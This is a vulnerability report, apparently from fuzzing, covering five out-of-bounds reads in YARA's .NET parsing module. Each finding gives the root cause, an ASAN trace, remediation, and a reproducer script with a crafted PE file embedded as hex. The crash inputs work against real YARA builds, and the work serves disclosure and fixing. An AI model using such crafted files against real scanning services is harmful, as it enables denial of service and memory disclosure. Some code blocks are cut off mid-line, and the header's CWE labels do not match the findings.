# yara

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-617, CWE-763
**Upstream report**: [#2238](https://github.com/VirusTotal/yara/issues/2238), [#2239](https://github.com/VirusTotal/yara/issues/2239)
**Evidence type**: ASAN

---


## Finding 1: Unvalidated CustomAttribute Type index causes out-of-bounds MemberRef row dereference (arvo_11945 ground truth)

- **Severity**: high
- **CWE**: CWE-125 (Out-of-bounds Read); root enabler CWE-190 (integer wraparound in table offset advance) + CWE-20 (improper input validation)
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `libyara/modules/dotnet.c:770:20 (WORD branch) and :757:20 (DWORD branch), in dotnet_parse_tilde_2`

**Root cause.** In the BIT_CUSTOMATTRIBUTE branch of dotnet_parse_tilde_2, the Type field of a CustomAttribute row is shifted right by 3 and used directly as a MemberRef table row index (type_index, dotnet.c:743/751) with no comparison against the real MemberRef row count and no upper-bound check. The code then computes memberref_row = memberref_ptr + (memberref_row_size * type_index) (dotnet.c:750) and dereferences it at :757 (DWORD branch) / :770 (WORD branch). memberref_ptr itself derives from table_offset, while each table's advance is row_size * num_rows computed in uint32_t from a file-controlled num_rows, and each table is only validated with a 1-byte fits_in_pe(pe, table_offset, 1) check (dotnet.c:436). The combined effect places memberref_row outside the scan buffer whenever num_rows and the Type index are inflated, producing an out-of-bounds read.

**Impact.** Any scenario that scans .NET files with YARA is affected: the yara CLI over a sample, a VirusTotal-style scanning service, a mail gateway, EDR on-access file scanning. A single crafted .NET file is enough to crash the scanning process (denial of service); the bytes read out of bounds also flow through the MemberRef->TypeRef second-level indirection into yara objects, giving information-disclosure semantics. Crash crash_0080_c3c7bc1b already reads an unmapped address and raises SEGV, proving the over-read can escape the heap allocation.

**Remediation.** Validate the index before following it: if (type_index >= rows.memberref) { row_ptr += row_size; continue; } (rows.memberref is the MemberRef row count read from the #~ header). More robustly, run fits_in_pe()/struct_fits_in_pe() over the whole row before dereferencing memberref_row and typeref_row; perform the table_offset/row_ptr advance with size_t and check row_size * num_rows for overflow (or use 64-bit arithmetic); and replace the 1-byte start-of-table check with a check on the whole table extent table_offset + row_size * num_rows. Upstream fixed this class of bug in later YARA releases by validating num_rows and the index sizes against each other.

**Reproduction.**

- PoC file: `afl_crashes/crash_0008_14a95be7 (md5 14a95be7a1621bd6605b63cdfd09f8ab, 1144 bytes)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==177==ERROR: AddressSanitizer: use-after-poison on address 0x7b45f19d0c2c at pc 0x56184f0d374b bp 0x7fffb92b36f0 sp 0x7fffb92b36e8
READ of size 2 at 0x7b45f19d0c2c thread T0
    #0 0x56184f0d374a in dotnet_parse_tilde_2 /src/yara/libyara/modules/dotnet.c:770:20
    #1 0x56184f0d6bbb in dotnet_parse_tilde /src/yara/libyara/modules/dotnet.c:1509:3
    #2 0x56184f0d8a4b in dotnet_parse_com /src/yara/libyara/modules/dotnet.c:1596:5
    #3 0x56184f0db912 in dotnet__load /src/yara/libyara/modules/dotnet.c:1716:9
    #4 0x56184f069242 in yr_modules_load /src/yara/libyara/modules.c:175:16
    #5 0x56184f0fdfd4 in yr_execute_code /src/yara/libyara/exec.c:962:18
    #6 0x56184f078e56 in yr_scanner_scan_mem_blocks /src/yara/libyara/scanner.c:435:3
    #7 0x56184f0735b9 in yr_rules_scan_mem_blocks /src/yara/libyara/rules.c:217:12
    #8 0x56184f0735b9 in yr_rules_scan_mem /src/yara/libyara/rules.c:267:10
    #9 0x56184f04c9c5 in LLVMFuzzerTestOneInput /src/yara/tests/oss-fuzz/harness.c:75:3
    #10 0x56184f172679 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #11 0x56184f172479 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #12 0x56184f17201b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #13 0x7f45f4048082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #14 0x56184ef666ad in _start (/out/dotnet_fuzzer+0x5d6ad)

0x7b45f19d0c2c is located 50220 bytes inside of 1048576-byte region [0x7b45f19c4800,0x7b45f1ac4800)
allocated by thread T0 here:
    #0 0x56184f009e34 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x56184f1725b1 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:233:41

SUMMARY: AddressSanitizer: use-after-poison /src/yara/libyara/modules/d
```

**Reproducer command.**

```bash
set -e
mkdir -p /tmp/arvo_11945 && cd /tmp/arvo_11945
# --- 1. restore the POC from the hex embedded in this report (poc_hex field == the heredoc below) ---
cat > poc.hex <<'POC_HEX'
4d5a000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000040000000
504500004c010000000000000000000000000000e00002010b01000000000000
0000000000000000000000000000000000000000000000000000000000020000
0000000000000000000000000000000000200000000400000000000003000000
0000000000000000000000000000000000000000100000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000200004800000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
4800000002000500000300000001000001000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
42534a4201000100000000000c00000076342e302e3330333139000000000300
0001000044000000237e0000440100002100000023537472696e677300000000
680100001000000023426c6f6200000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000002000001031400000000000000000000000000000100000001000000
0100000001000000000000000000000000000000000000000000000000000e00
fbff000000666f6f2e6578650047756964417474726962757465006d73636f72
6c69620000000000000568656c6c6f08010005776f726c64
POC_HEX
xxd -r -p poc.hex poc.bin   # -> /tmp/arvo_11945/poc.bin
# --- 2. get the vulnerable source version (YARA 3.8.1) and build dotnet_fuzzer with ASAN + libFuzzer ---
# dependencies: clang / clang++ / make / autoconf / automake / libtool / bison / flex
#       (ubuntu: apt-get install -y clang make autoconf automake libtool bison flex pkg-config)
git clone --depth 1 --branch v3.8.1 https://github.com/VirusTotal/yara.git yara
cd yara
./bootstrap.sh
# --enable-dotnet turns on the dotnet module (equivalent to -DDOTNET_MODULE in CFLAGS)
./configure --enable-dotnet CC=clang CXX=clang++ \
  CFLAGS="-g -
```

---

## Finding 2: Out-of-bounds read of the Module table Name field: row count is file-controlled and only a 1-byte bound check is done

- **Severity**: high
- **CWE**: CWE-125 (Out-of-bounds Read); root enabler CWE-190 (integer wraparound) + CWE-20 (improper input validation)
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `libyara/modules/dotnet.c:458:13 in dotnet_parse_tilde_2 (BIT_MODULE branch)`

**Root cause.** The BIT_MODULE branch only performs a one-byte fits_in_pe(pe, table_offset, 1) check (dotnet.c:436) before reading num_rows straight from the #~ stream header and using it to advance table_offset. When row_size * num_rows wraps in uint32_t, or a previous table's parsing pushes table_offset past pe->data_size, the read of module_table->Name at dotnet.c:458 pulls bytes from outside the input buffer, which are then used as a #Strings heap index by pe_get_dotnet_string.

**Impact.** The Module table Name is the assembly name and feeds dotnet.module_name directly - the exact field the harness rule matches on. Bytes read out of bounds replace the real module name, which both lets a malicious sample spoof/evade dotnet.module_name based detection and acts as an information-disclosure primitive (whether a rule matches becomes a side channel on the over-read bytes). If the over-read address hits an unmapped page the process dies with SIGSEGV (denial of service).

**Remediation.** Validate the whole row before touching module_table->Name: if (!fits_in_pe(pe, table_offset, row_size)) break;/return;; bound num_rows (e.g. require table_offset + (uint64_t) row_size * num_rows <= pe->data_size); and validate the index inside pe_get_dotnet_string against the #Strings stream size, returning NULL instead of dereferencing an out-of-range string index.

**Reproduction.**

- PoC file: `afl_crashes/crash_0014_1f4d8719 (md5 1f4d8719301b11bbc704eb6992a77438, 1152 bytes)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==303==ERROR: AddressSanitizer: use-after-poison on address 0x7b966f1c4c81 at pc 0x55ff597ba4e7 bp 0x7ffe7507e4f0 sp 0x7ffe7507e4e8
READ of size 4 at 0x7b966f1c4c81 thread T0
    #0 0x55ff597ba4e6 in dotnet_parse_tilde_2 /src/yara/libyara/modules/dotnet.c:458:13
    #1 0x55ff597bdbbb in dotnet_parse_tilde /src/yara/libyara/modules/dotnet.c:1509:3
    #2 0x55ff597bfa4b in dotnet_parse_com /src/yara/libyara/modules/dotnet.c:1596:5
    #3 0x55ff597c2912 in dotnet__load /src/yara/libyara/modules/dotnet.c:1716:9
    #4 0x55ff59750242 in yr_modules_load /src/yara/libyara/modules.c:175:16
    #5 0x55ff597e4fd4 in yr_execute_code /src/yara/libyara/exec.c:962:18
    #6 0x55ff5975fe56 in yr_scanner_scan_mem_blocks /src/yara/libyara/scanner.c:435:3
    #7 0x55ff5975a5b9 in yr_rules_scan_mem_blocks /src/yara/libyara/rules.c:217:12
    #8 0x55ff5975a5b9 in yr_rules_scan_mem /src/yara/libyara/rules.c:267:10
    #9 0x55ff597339c5 in LLVMFuzzerTestOneInput /src/yara/tests/oss-fuzz/harness.c:75:3
    #10 0x55ff59859679 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #11 0x55ff59859479 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #12 0x55ff5985901b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #13 0x7f9671925082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #14 0x55ff5964d6ad in _start (/out/dotnet_fuzzer+0x5d6ad)

0x7b966f1c4c81 is located 1153 bytes inside of 1048576-byte region [0x7b966f1c4800,0x7b966f2c4800)
allocated by thread T0 here:
    #0 0x55ff596f0e34 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x55ff598595b1 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:233:41

SUMMARY: AddressSanitizer: use-after-poison /src/yara/libyara/modules/do
```

**Reproducer command.**

```bash
set -e
mkdir -p /tmp/arvo_11945 && cd /tmp/arvo_11945
# --- 1. restore the POC from the hex embedded in this report (poc_hex field == the heredoc below) ---
cat > poc.hex <<'POC_HEX'
4d5a000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000040000000
504500004c010000000000000000000000000000e00002010b01000000000000
0000000000000000000000000000000000000000000000000000000000020000
0000000000000000000000000000000000200000000400000000000003000000
0000000000000000000000000000000000000000100000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000200004800000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
4800000002000500000300000001000001000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
42534a4201000100000000000c00000076342e302e3330333139000000000300
000100005a000000237e00005c0100002100000023537472696e677300000000
800100001000000023426c6f6200000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000002000501ffffff800000000000000000000000000100000002000000
0100000001000000000001000000000000000000000000000000000000000000
0900000000000000110000000000000000000e000b0000000000000000666f6f
2e6578650047756964417474726962757465006d73636f726c69620000000000
POC_HEX
xxd -r -p poc.hex poc.bin   # -> /tmp/arvo_11945/poc.bin
# --- 2. get the vulnerable source version (YARA 3.8.1) and build dotnet_fuzzer with ASAN + libFuzzer ---
# dependencies: clang / clang++ / make / autoconf / automake / libtool / bison / flex
#       (ubuntu: apt-get install -y clang make autoconf automake libtool bison flex pkg-config)
git clone --depth 1 --branch v3.8.1 https://github.com/VirusTotal/yara.git yara
cd yara
./bootstrap.sh
# --enable-dotnet turns on the dotnet module (equivalent to -DDOTNET_MODULE in CFLAGS)
./configure --enable-dotnet CC=clang CXX=clang++ 
```

---

## Finding 3: Out-of-bounds read of the TypeRef row Name field (unchecked MemberRef -> TypeRef indirection)

- **Severity**: high
- **CWE**: CWE-125 (Out-of-bounds Read) + CWE-20 (improper input validation)
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `libyara/modules/dotnet.c:802:38 and :807:38 in dotnet_parse_tilde_2`

**Root cause.** Continuing the MemberRef parsing of RC-1: after extracting the Class index from memberref_row (>> 3) the code computes typeref_row = typeref_ptr + (typeref_row_size * class_index) without comparing class_index against the real TypeRef row count and without any fits_in_pe check on typeref_row, then immediately reads the Name field via *(DWORD*)typeref_row at dotnet.c:802 (4-byte index branch) / *(WORD*)typeref_row at :807 (2-byte index branch). Like memberref_ptr, typeref_ptr derives from a table_offset that can wrap, so the second-level indirection can leave the input buffer.

**Impact.** Same second-level indirection family as RC-1: the over-read TypeRef Name is compared against "GuidAttribute" and written into typelib / typelib_type_refs objects. It is likewise usable as an information-disclosure primitive and can raise SIGSEGV (denial of service) when the address is unmapped.

**Remediation.** Bound class_index (class_index < rows.typeref) and validate typeref_row with fits_in_pe(pe, typeref_row, typeref_row_size) before dereferencing; also verify that the TypeRef table extent (rows.typeref * typeref_row_size starting at typeref_ptr) lies inside pe->data_size before using it.

**Reproduction.**

- PoC file: `afl_crashes/crash_0001_028bd42d (md5 028bd42df09ad2d47e61f7f529bdc9e2, 1152 bytes)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==30==ERROR: AddressSanitizer: use-after-poison on address 0x7bd5003c8980 at pc 0x55a5391115e0 bp 0x7ffff00a3870 sp 0x7ffff00a3868
READ of size 4 at 0x7bd5003c8980 thread T0
    #0 0x55a5391115df in dotnet_parse_tilde_2 /src/yara/libyara/modules/dotnet.c:802:38
    #1 0x55a539114bbb in dotnet_parse_tilde /src/yara/libyara/modules/dotnet.c:1509:3
    #2 0x55a539116a4b in dotnet_parse_com /src/yara/libyara/modules/dotnet.c:1596:5
    #3 0x55a539119912 in dotnet__load /src/yara/libyara/modules/dotnet.c:1716:9
    #4 0x55a5390a7242 in yr_modules_load /src/yara/libyara/modules.c:175:16
    #5 0x55a53913bfd4 in yr_execute_code /src/yara/libyara/exec.c:962:18
    #6 0x55a5390b6e56 in yr_scanner_scan_mem_blocks /src/yara/libyara/scanner.c:435:3
    #7 0x55a5390b15b9 in yr_rules_scan_mem_blocks /src/yara/libyara/rules.c:217:12
    #8 0x55a5390b15b9 in yr_rules_scan_mem /src/yara/libyara/rules.c:267:10
    #9 0x55a53908a9c5 in LLVMFuzzerTestOneInput /src/yara/tests/oss-fuzz/harness.c:75:3
    #10 0x55a5391b0679 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #11 0x55a5391b0479 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #12 0x55a5391b001b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #13 0x7fd502b06082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #14 0x55a538fa46ad in _start (/out/dotnet_fuzzer+0x5d6ad)

0x7bd5003c8980 is located 16768 bytes inside of 1048576-byte region [0x7bd5003c4800,0x7bd5004c4800)
allocated by thread T0 here:
    #0 0x55a539047e34 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x55a5391b05b1 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:233:41

SUMMARY: AddressSanitizer: use-after-poison /src/yara/libyara/modules/do
```

**Reproducer command.**

```bash
set -e
mkdir -p /tmp/arvo_11945 && cd /tmp/arvo_11945
# --- 1. restore the POC from the hex embedded in this report (poc_hex field == the heredoc below) ---
cat > poc.hex <<'POC_HEX'
4d5a000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000040000000
504500004c010000000000000000000000000000e00002010b01000000000000
0000000000000000000000000000000000000000000000000000000000020000
0000000000000000000000000000000000200000000400000000000003000000
0000000000000000000000000000000000000000100000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000200004800000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
4800000002000500000300000001000001000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
42534a4201000100000000000c00000076342e302e3330333139000000000300
000100005a000000237e00005c0100002100000023537472696e677300000000
800100001000000023426c6f6200000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000002000501031400000000000000000000000000000100000002000000
0100000001000000000001000000000000000000000000000000000000000000
0900000000000000113100000000000000000e000b0000000000000000666f6f
2e6578650047756964417474726962757465006d73636f726c69620000000000
POC_HEX
xxd -r -p poc.hex poc.bin   # -> /tmp/arvo_11945/poc.bin
# --- 2. get the vulnerable source version (YARA 3.8.1) and build dotnet_fuzzer with ASAN + libFuzzer ---
# dependencies: clang / clang++ / make / autoconf / automake / libtool / bison / flex
#       (ubuntu: apt-get install -y clang make autoconf automake libtool bison flex pkg-config)
git clone --depth 1 --branch v3.8.1 https://github.com/VirusTotal/yara.git yara
cd yara
./bootstrap.sh
# --enable-dotnet turns on the dotnet module (equivalent to -DDOTNET_MODULE in CFLAGS)
./configure --enable-dotnet CC=clang CXX=clang++ 
```

---

## Finding 4: #US user-string heap: blob length is not validated against remaining buffer size, causing an out-of-bounds memcpy read

- **Severity**: high
- **CWE**: CWE-125 (Out-of-bounds Read) + CWE-805 (buffer access with incorrect length value)
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `libyara/modules/dotnet.c:234:7 (caller, dotnet_parse_us) -> libyara/object.c:1088:5 (__asan_memcpy intercepted inside yr_object_set_string)`

**Root cause.** dotnet_parse_us decodes the #US item length with dotnet_parse_blob_entry (ECMA-335 II.24.2.4) and only checks fits_in_pe(pe, offset, blob_result.length) - i.e. that a length-sized region starting at offset is inside the PE. But the bytes actually copied start at offset + blob_result.size; set_sized_string then passes (char*)offset and blob_result.length straight to yr_object_set_string, whose memcpy(dest, src, length) runs past the end of the scan buffer when a blob straddles the input tail. That is why the ASAN top frame lands in __asan_memcpy / libyara/object.c:1088.

**Impact.** user_strings is an exposed dotnet module field, so the over-read heap content is copied wholesale into yara objects: this is a direct information-disclosure primitive (an attacker can exfiltrate over-read memory through a dotnet.user_strings rule). A memcpy that reaches an unmapped page raises SIGSEGV.

**Remediation.** Validate the actual copy range: if (!fits_in_pe(pe, offset + blob_result.size, blob_result.length)) { ... return; }; also cap blob_result.length by the remaining #US stream size and ensure the loop's offset stays <= end_of_header after every advance.

**Reproduction.**

- PoC file: `afl_crashes/crash_0011_1cd3ebb9 (md5 1cd3ebb98b4671baf2619be46ec3a83f, 1029 bytes)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==240==ERROR: AddressSanitizer: use-after-poison on address 0x7b7f26bc4c05 at pc 0x55fda64b5adb bp 0x7fff23a2b650 sp 0x7fff23a2ae10
READ of size 4 at 0x7b7f26bc4c05 thread T0
    #0 0x55fda64b5ada in __asan_memcpy /src/llvm-project/compiler-rt/lib/asan/asan_interceptors_memintrinsics.cpp:63:3
    #1 0x55fda651a852 in yr_object_set_string /src/yara/libyara/object.c:1088:5
    #2 0x55fda6572055 in dotnet_parse_us /src/yara/libyara/modules/dotnet.c:234:7
    #3 0x55fda6586ae6 in dotnet_parse_com /src/yara/libyara/modules/dotnet.c:1599:5
    #4 0x55fda6589912 in dotnet__load /src/yara/libyara/modules/dotnet.c:1716:9
    #5 0x55fda6517242 in yr_modules_load /src/yara/libyara/modules.c:175:16
    #6 0x55fda65abfd4 in yr_execute_code /src/yara/libyara/exec.c:962:18
    #7 0x55fda6526e56 in yr_scanner_scan_mem_blocks /src/yara/libyara/scanner.c:435:3
    #8 0x55fda65215b9 in yr_rules_scan_mem_blocks /src/yara/libyara/rules.c:217:12
    #9 0x55fda65215b9 in yr_rules_scan_mem /src/yara/libyara/rules.c:267:10
    #10 0x55fda64fa9c5 in LLVMFuzzerTestOneInput /src/yara/tests/oss-fuzz/harness.c:75:3
    #11 0x55fda6620679 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #12 0x55fda6620479 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #13 0x55fda662001b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #14 0x7f7f292ab082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #15 0x55fda64146ad in _start (/out/dotnet_fuzzer+0x5d6ad)

0x7b7f26bc4c05 is located 1029 bytes inside of 1048576-byte region [0x7b7f26bc4800,0x7b7f26cc4800)
allocated by thread T0 here:
    #0 0x55fda64b7e34 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x55fda66205b1 in ExecuteFilesOnyByOne /src/aflplusplus/utils/
```

**Reproducer command.**

```bash
set -e
mkdir -p /tmp/arvo_11945 && cd /tmp/arvo_11945
# --- 1. restore the POC from the hex embedded in this report (poc_hex field == the heredoc below) ---
cat > poc.hex <<'POC_HEX'
4d5a000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000040000000
504500004c010000000000000000000000000000e00002010b01000000000000
0000000000000000000000000000000000000000000000000000000000020000
0000000000000000000000000000000000200000000400000000000003000000
0000000000000000000000000000000000000000100000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000200004800000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
4800000002000500000300000001000001000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
42534a4201000100000000000c00000076342e302e3330333139000000000100
0001000005000000235553000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0004414141
POC_HEX
xxd -r -p poc.hex poc.bin   # -> /tmp/arvo_11945/poc.bin
# --- 2. get the vulnerable source version (YARA 3.8.1) and build dotnet_fuzzer with ASAN + libFuzzer ---
# dependencies: clang / clang++ / make / autoconf / automake / libtool / bison / flex
#       (ubuntu: apt-get install -y clang make autoconf automake libtool bison flex pkg-config)
git clone --depth 1 --branch v3.8.1 https://github.com/VirusTotal/yara.git yara
cd yara
./bootstrap.sh
# --enable-dotnet turns on the dotnet module (equivalent to -DDOTNET_MODULE in CFLAGS)
./configure --enable-dotnet CC=clang CXX=clang++ \
  CFLAGS="-g -O1 -fno-omit-frame-pointer -fsanitize=address" \
  CXXFLAGS="-g -O1 -fno-omit-frame-pointer -fsanitize=address" \
  LDFLAGS="-fsanitize=address"
make -j"$(nproc)" libyara.la
# reuse the repository's own OSS-Fuzz harness: tests/oss-fuzz/dotnet_fuzzer.cc
```

---

## Finding 5: CustomAttribute typelib path: out-of-bounds pointer dereference plus an unbounded fixed-128-byte strncpy

- **Severity**: medium
- **CWE**: CWE-125 (Out-of-bounds Read)
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `libyara/modules/dotnet.c:868:31 and :882:15 in dotnet_parse_tilde_2`

**Root cause.** After advancing blob_offset, the typelib branch only bounds-checks 'blob_offset + blob_length >= pe->data + pe->data_size' while still using blob_offset itself in the computation: dotnet.c:868 first dereferences *blob_offset (which may already be past the input tail), then dotnet.c:882 executes strncpy(typelib, (char*) blob_offset, MAX_TYPELIB_SIZE) with the fixed MAX_TYPELIB_SIZE (128) as the copy length, ignoring the bytes remaining in the buffer, so 128 bytes are copied from an out-of-bounds address into the stack typelib buffer.

**Impact.** The over-read bytes are copied into the stack typelib buffer and stored in the dotnet.typelib object, giving information disclosure; a far-enough blob_offset also hits unmapped pages and crashes. Only 2 crash inputs reached this path, making it harder to trigger than RC-1/6/7, hence medium severity.

**Remediation.** Base every bound check on both (ptr, len) and the remaining buffer: guard with if (!fits_in_pe(pe, blob_offset, 1)) before dereferencing, and replace the strncpy length with min(MAX_TYPELIB_SIZE, pe->data + pe->data_size - blob_offset) while keeping the typelib[MAX_TYPELIB_SIZE] = '\0' terminator.

**Reproduction.**

- PoC file: `afl_crashes/crash_0006_0f7c72ed (md5 0f7c72eda288efa9a9f4248d3aa74e5c, 1145 bytes)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==135==ERROR: AddressSanitizer: use-after-poison on address 0x7ba0c64c4c79 at pc 0x55e7f923eeda bp 0x7ffeb5562510 sp 0x7ffeb5561cc8
READ of size 255 at 0x7ba0c64c4c79 thread T0
    #0 0x55e7f923eed9 in strncpy /src/llvm-project/compiler-rt/lib/asan/asan_interceptors.cpp:630:5
    #1 0x55e7f9318f27 in dotnet_parse_tilde_2 /src/yara/libyara/modules/dotnet.c:882:15
    #2 0x55e7f9324bbb in dotnet_parse_tilde /src/yara/libyara/modules/dotnet.c:1509:3
    #3 0x55e7f9326a4b in dotnet_parse_com /src/yara/libyara/modules/dotnet.c:1596:5
    #4 0x55e7f9329912 in dotnet__load /src/yara/libyara/modules/dotnet.c:1716:9
    #5 0x55e7f92b7242 in yr_modules_load /src/yara/libyara/modules.c:175:16
    #6 0x55e7f934bfd4 in yr_execute_code /src/yara/libyara/exec.c:962:18
    #7 0x55e7f92c6e56 in yr_scanner_scan_mem_blocks /src/yara/libyara/scanner.c:435:3
    #8 0x55e7f92c15b9 in yr_rules_scan_mem_blocks /src/yara/libyara/rules.c:217:12
    #9 0x55e7f92c15b9 in yr_rules_scan_mem /src/yara/libyara/rules.c:267:10
    #10 0x55e7f929a9c5 in LLVMFuzzerTestOneInput /src/yara/tests/oss-fuzz/harness.c:75:3
    #11 0x55e7f93c0679 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #12 0x55e7f93c0479 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #13 0x55e7f93c001b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #14 0x7fa0c8b57082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #15 0x55e7f91b46ad in _start (/out/dotnet_fuzzer+0x5d6ad)

0x7ba0c64c4c79 is located 1145 bytes inside of 1048576-byte region [0x7ba0c64c4800,0x7ba0c65c4800)
allocated by thread T0 here:
    #0 0x55e7f9257e34 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
